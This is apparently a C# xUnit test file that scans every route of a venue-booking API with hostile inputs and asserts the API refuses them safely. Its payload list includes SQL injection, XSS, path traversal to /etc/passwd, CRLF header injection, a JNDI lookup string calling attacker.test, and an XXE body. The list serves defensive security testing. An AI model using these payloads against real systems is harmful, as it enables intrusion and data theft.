using System.Net;
using System.Text;
using System.Text.Json;
using System.Text.RegularExpressions;
using Microsoft.AspNetCore.Hosting;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.DependencyInjection;
using VenueFlow.Infrastructure.Persistence;
using VenueFlow.Infrastructure.Seeding;

namespace VenueFlow.Tests.Api;

/// <summary>The demo seed with the AI rate limits raised, so the scan isn't cut short by 429s.</summary>
public sealed class InputScanApiFactory : SeededApiFactory
{
    protected override void ConfigureWebHost(IWebHostBuilder builder)
    {
        base.ConfigureWebHost(builder);
        builder.UseSetting("Ai:PermitPerMinute", "10000");
    }
}

/// <summary>
/// An OWASP-style input scan over every mapped route (taken from the route
/// inventory, so a new route is scanned without editing this file): injection,
/// script, traversal, header-splitting, template and oversized values in path
/// segments, query strings, JSON bodies and headers, plus malformed bodies.
/// Each answer must be a handled refusal or success (never 5xx), JSON when it
/// has a body, never reflect markup unescaped, never set a cookie it was asked
/// to, and leave the seeded data as it was.
/// </summary>
public sealed class InputScanTests(InputScanApiFactory factory) : IClassFixture<InputScanApiFactory>
{
    /// <summary>The scanned values, one per attack class.</summary>
    public static readonly IReadOnlyList<string> Hostile =
    [
        "' OR '1'='1' --",
        "1; DROP TABLE bookings; --",
        "\" UNION SELECT password_hash FROM users --",
        "<script>alert(1)</script>",
        "\"><img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "../../../../etc/passwd",
        "..\\..\\windows\\win.ini",
        "line\r\nSet-Cookie: injected=1",
        "{{7*7}}${7*7}<%= 7*7 %>",
        "${jndi:ldap://attacker.test/a}",
        "%s%s%s%n%x",
        "\u0000nul‮evil﻿",
        "-99999999999999999999",
        "NaN",
        new string('A', 20_000),
    ];

    /// <summary>Every field name a route body reads, set to one hostile value.</summary>
    private static readonly string[] BodyFields =
    [
        "email", "password", "name", "timeZoneId", "description", "city", "addressLine", "accessibilityNotes",
        "venueId", "roomId", "startUtc", "partySize", "quoteId", "holdId", "currency", "expectedRefundMinor",
        "text", "question", "description", "reason", "note", "body", "title", "timeZone",
    ];

    private static readonly string[] QueryFields =
    [
        "city", "q", "guests", "date", "from", "to", "when", "page", "pageSize", "cursor", "roomId", "partySize", "currency", "status",
    ];

    [Fact]
    public async Task Hostile_path_segments_and_query_strings_never_break_a_route()
    {
        var failures = new List<string>();
        await using var callers = await CallersAsync();
        foreach (var route in ScannedRoutes())
        {
            var client = callers.For(route);
            // URLs are capped well below the 20,000-character value; bodies carry it whole.
            foreach (var value in Hostile.Select(item => item.Length > 2_000 ? item[..2_000] : item))
            {
                // A NUL in a path segment is refused by the server before routing (TestServer throws instead).
                var path = Fill(route.Route, _ => Uri.EscapeDataString(value.Replace("\0", string.Empty, StringComparison.Ordinal)));
                await CheckAsync(failures, client, Request(route, path, body: null), $"{route.Method} {route.Route} path={Short(value)}");

                var query = string.Join('&', QueryFields.Select(field => $"{field}={Uri.EscapeDataString(value)}"));
                await CheckAsync(failures, client, Request(route, Fill(route.Route, Real) + "?" + query, body: null), $"{route.Method} {route.Route} query={Short(value)}");
            }
        }

        Assert.True(failures.Count == 0, string.Join("\n", failures));
        await AssertSeedUntouchedAsync();
    }

    [Fact]
    public async Task Hostile_json_fields_and_headers_never_break_a_route()
    {
        var failures = new List<string>();
        await using var callers = await CallersAsync();
        foreach (var route in ScannedRoutes().Where(route => route.Method is "POST" or "PUT"))
        {
            var client = callers.For(route);
            var path = Fill(route.Route, Real);
            foreach (var value in Hostile)
            {
                var fields = BodyFields.Distinct().ToDictionary(field => field, _ => (object)value);
                fields["rooms"] = new[] { new { id = value, name = value, capacity = value } };
                fields["rules"] = new[] { new { weekday = value, start = value, end = value } };
                var request = Request(route, path, JsonSerializer.Serialize(fields));
                request.Headers.TryAddWithoutValidation("Idempotency-Key", value.Replace("\r\n", " ", StringComparison.Ordinal));
                request.Headers.TryAddWithoutValidation("If-Match", "\"" + value.Replace("\r\n", " ", StringComparison.Ordinal) + "\"");
                await CheckAsync(failures, client, request, $"{route.Method} {route.Route} body={Short(value)}");
            }
        }

        Assert.True(failures.Count == 0, string.Join("\n", failures));
        await AssertSeedUntouchedAsync();
    }

    [Fact]
    public async Task Malformed_bodies_are_refused_without_a_server_error()
    {
        var nested = new string('[', 5_000) + new string(']', 5_000);
        var bodies = new (string Label, string Text, string ContentType)[]
        {
            ("truncated", "{\"email\":", "application/json"),
            ("array", "[1,2,3]", "application/json"),
            ("null", "null", "application/json"),
            ("string", "\"just a string\"", "application/json"),
            ("nested", nested, "application/json"),
            ("duplicate keys", "{\"quoteId\":\"" + Guid.NewGuid() + "\",\"quoteId\":\"x\"}", "application/json"),
            ("comments", "{/* x */\"email\":\"a\"}", "application/json"),
            ("big", "{\"name\":\"" + new string('x', 1_100_000) + "\"}", "application/json"),
            ("text/plain", "email=a&password=b", "text/plain"),
            ("form", "email=a&password=b", "application/x-www-form-urlencoded"),
            ("xml", "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>", "application/xml"),
        };

        var failures = new List<string>();
        await using var callers = await CallersAsync();
        foreach (var route in ScannedRoutes().Where(route => route.Method is "POST" or "PUT"))
        {
            foreach (var (label, text, contentType) in bodies)
            {
                var request = new HttpRequestMessage(new HttpMethod(route.Method), Fill(route.Route, Real))
                {
                    Content = new StringContent(text, Encoding.UTF8, contentType),
                };
                await CheckAsync(failures, callers.For(route), request, $"{route.Method} {route.Route} {label}");
            }
        }

        Assert.True(failures.Count == 0, string.Join("\n", failures));
        await AssertSeedUntouchedAsync();
    }

    [Fact]
    public async Task Injected_sign_in_values_never_sign_anyone_in()
    {
        using var client = factory.CreateClient();
        foreach (var value in Hostile.Take(3))
        {
            foreach (var body in new[] { new { email = value, password = value }, new { email = "guest@example.test", password = value } })
            {
                using var response = await client.PostAsync("/api/auth/login", new StringContent(JsonSerializer.Serialize(body), Encoding.UTF8, "application/json"));
                Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode);
                Assert.False(response.Headers.Contains("Set-Cookie"), Short(value));
            }
        }

        using var me = await client.GetAsync("/api/auth/me");
        Assert.Equal(HttpStatusCode.Unauthorized, me.StatusCode);
    }

    private IEnumerable<RouteAccess> ScannedRoutes()
    {
        using var client = factory.CreateClient();
        return RouteInventory.Read(factory.Services)
            .Where(route => route.Method != "ANY" && !route.Route.StartsWith("/api/auth/logout", StringComparison.Ordinal))
            .ToList();
    }

    private static async Task CheckAsync(List<string> failures, HttpClient client, HttpRequestMessage request, string label)
    {
        using (request)
        using (var response = await client.SendAsync(request))
        {
            var text = await response.Content.ReadAsStringAsync();
            var mediaType = response.Content.Headers.ContentType?.MediaType;
            if ((int)response.StatusCode >= 500)
            {
                failures.Add($"{label}: {(int)response.StatusCode}");
            }
            // The framework's OpenAPI route (mapped in Development only) names an unknown
            // document in a text/plain 404; nosniff (checked below) keeps that text inert.
            else if (text.Length > 0 && mediaType is not ("application/json" or "application/problem+json")
                && !(label.StartsWith("GET /openapi/", StringComparison.Ordinal) && mediaType == "text/plain" && response.StatusCode == HttpStatusCode.NotFound))
            {
                failures.Add($"{label}: {(int)response.StatusCode} answered {mediaType ?? "no content type"}: [{text}]");
            }
            else if (mediaType != "text/plain" && (text.Contains("<script", StringComparison.OrdinalIgnoreCase) || text.Contains("<img", StringComparison.OrdinalIgnoreCase)))
            {
                failures.Add($"{label}: markup reflected unescaped: {text[..Math.Min(text.Length, 400)]}");
            }
            else if (text.Contains("\"exception\"", StringComparison.Ordinal) || text.Contains(" at ", StringComparison.Ordinal) && text.Contains(".cs:line", StringComparison.Ordinal))
            {
                failures.Add($"{label}: exception details in the response");
            }
            else if (!response.Headers.TryGetValues("X-Content-Type-Options", out var sniff) || !sniff.Contains("nosniff"))
            {
                failures.Add($"{label}: no X-Content-Type-Options: nosniff");
            }
            else if (response.Headers.TryGetValues("Set-Cookie", out var cookies) && cookies.Any(cookie => cookie.Contains("injected", StringComparison.Ordinal)))
            {
                failures.Add($"{label}: injected cookie set");
            }
        }
    }

    private static HttpRequestMessage Request(RouteAccess route, string path, string? body)
    {
        var request = new HttpRequestMessage(new HttpMethod(route.Method), path);
        if (route.Method is "POST" or "PUT")
        {
            request.Content = new StringContent(body ?? "{}", Encoding.UTF8, "application/json");
        }

        return request;
    }

    /// <summary>Route parameters that reach real seeded records, so the scan gets past the not-found checks.</summary>
    private static string Real(string name) => name switch
    {
        "id" or "venueId" => DemoVenues.RiversideStudioId.ToString(),
        "roomId" => DemoSchedules.QuietRoomId.ToString(),
        "kind" => "house_rules",
        "version" => "1",
        "documentName" => "v1",
        _ => Guid.NewGuid().ToString(),
    };

    private static string Fill(string route, Func<string, string> value) =>
        Regex.Replace(route, "{(?<name>[^}]+)}", match => value(match.Groups["name"].Value));

    private static string Short(string value)
    {
        var printable = new string(value.Take(24).Select(c => char.IsControl(c) ? '·' : c).ToArray());
        return value.Length > 24 ? printable + $"…({value.Length})" : printable;
    }

    private async Task AssertSeedUntouchedAsync()
    {
        using var scope = factory.Services.CreateScope();
        var db = scope.ServiceProvider.GetRequiredService<VenueFlowDbContext>();
        var riverside = await db.Venues.SingleAsync(venue => venue.Id == DemoVenues.RiversideStudioId);
        Assert.Equal(DemoAccounts.HostId, riverside.HostId);
        Assert.DoesNotContain(await db.Venues.Select(venue => venue.Name).ToListAsync(), name => Hostile.Contains(name));
        Assert.DoesNotContain(await db.Users.Select(user => user.Email).ToListAsync(), email => email.Contains('<') || email.Contains('\''));
        Assert.Empty(await db.Bookings.ToListAsync());
    }

    private async Task<Callers> CallersAsync() => new(
        factory.CreateClient(),
        await factory.SignedInClientAsync("guest@example.test"),
        await factory.SignedInClientAsync("host@example.test"));

    private sealed record Callers(HttpClient Anonymous, HttpClient Guest, HttpClient Host) : IAsyncDisposable
    {
        /// <summary>The caller the route admits, so its validation (not the authorization check) is what's scanned.</summary>
        public HttpClient For(RouteAccess route) => route.Access switch
        {
            "host" => Host,
            RouteInventory.Public => Anonymous,
            _ => Guest,
        };

        public ValueTask DisposeAsync()
        {
            Anonymous.Dispose();
            Guest.Dispose();
            Host.Dispose();
            return ValueTask.CompletedTask;
        }
    }
}
